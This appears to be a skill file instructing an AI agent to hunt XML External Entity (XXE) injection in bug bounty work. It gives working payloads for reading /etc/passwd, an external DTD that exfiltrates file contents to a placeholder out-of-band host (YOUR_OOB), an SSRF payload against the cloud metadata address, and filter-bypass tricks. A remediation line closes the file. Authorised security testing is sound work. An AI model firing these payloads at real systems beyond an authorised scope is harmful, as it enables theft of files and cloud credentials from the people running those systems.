---
name: bb-xxe
description: Hunt XML External Entity injection — in-band file read, blind/OOB exfiltration via external DTDs, XXE-to-SSRF, billion-laughs DoS, and XXE through non-obvious XML (SVG, DOCX/XLSX/OOXML, SOAP, SAML, RSS, SVG upload, content-type switch to XML). Use whenever the user mentions XXE, XML external entity, DOCTYPE/ENTITY, external DTD, OOB XML exfil, SVG/Office file upload parsing, or an endpoint that parses XML.
---

# XXE Hunter

XXE needs an XML parser that resolves external entities. The payoff: local file read, SSRF, or OOB exfiltration. Modern parsers often disable DTDs by default — the wins are in legacy/custom parsers and in XML hidden inside other formats.

## Find XML surfaces
- Obvious: `Content-Type: application/xml`/`text/xml`, SOAP, XML-RPC, SAML, RSS/Atom, sitemap upload.
- Hidden: switch a JSON endpoint to XML (`Content-Type: application/xml`), file uploads that are really XML (**SVG**, **DOCX/XLSX/PPTX** = zipped OOXML, `.xml` configs), SVG avatars, PDF generators.

## In-band file read
```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<r>&xxe;</r>
```
- Inject `&xxe;` where a value is reflected in the response.

## Blind / OOB (external DTD)
Host `evil.dtd`:
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://YOUR_OOB/?x=%file;'>">
%eval; %exfil;
```
Payload:
```xml
<!DOCTYPE r [ <!ENTITY % remote SYSTEM "http://YOUR_OOB/evil.dtd"> %remote; ]>
```
- Confirm via your OOB listener (interactsh/Collaborator). Use a PHP filter / error-based variant when file contents break URL rules.

## XXE → SSRF
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
<r>&xxe;</r>
```

## Filter / WAF bypass
- **Encoding**: UTF-16/UTF-7 document encoding, or `<?xml encoding="...">` to dodge signature filters.
- **Parameter entities** (`%`) when general entities are blocked.
- **Nested / external DTD** when inline DOCTYPE is stripped.
- **OOXML/SVG wrapper**: the parser inside the file-handling path often lacks the hardening of the main API.
- **php://filter** base64 wrapping to exfil binary/special-char files.

## Workflow
1. Find every XML/OOXML/SVG surface (include content-type switching and uploads).
2. Try in-band read; if no reflection, go blind with an external DTD + OOB listener.
3. Pivot to SSRF (cloud metadata) where file read is blocked.
4. Note DoS (billion laughs) only if in scope; it's destructive.

## Tooling
- `interactsh`/Collaborator for OOB; `nuclei` XXE templates; XXEinjector for automation; Burp to switch content-types and inject into uploads.

## Verdict + evidence
- Deliverable: the payload + the leaked file contents or the OOB callback (and SSRF response if used).
- Severity: P1 for sensitive file read / cloud-metadata SSRF / RCE-adjacent; P2 for confirmed blind OOB without high-value read.
- Remediation: disable DTDs/external entities in the parser (`FEATURE_SECURE_PROCESSING`, `disallow-doctype-decl`), across every XML entry point including uploads.
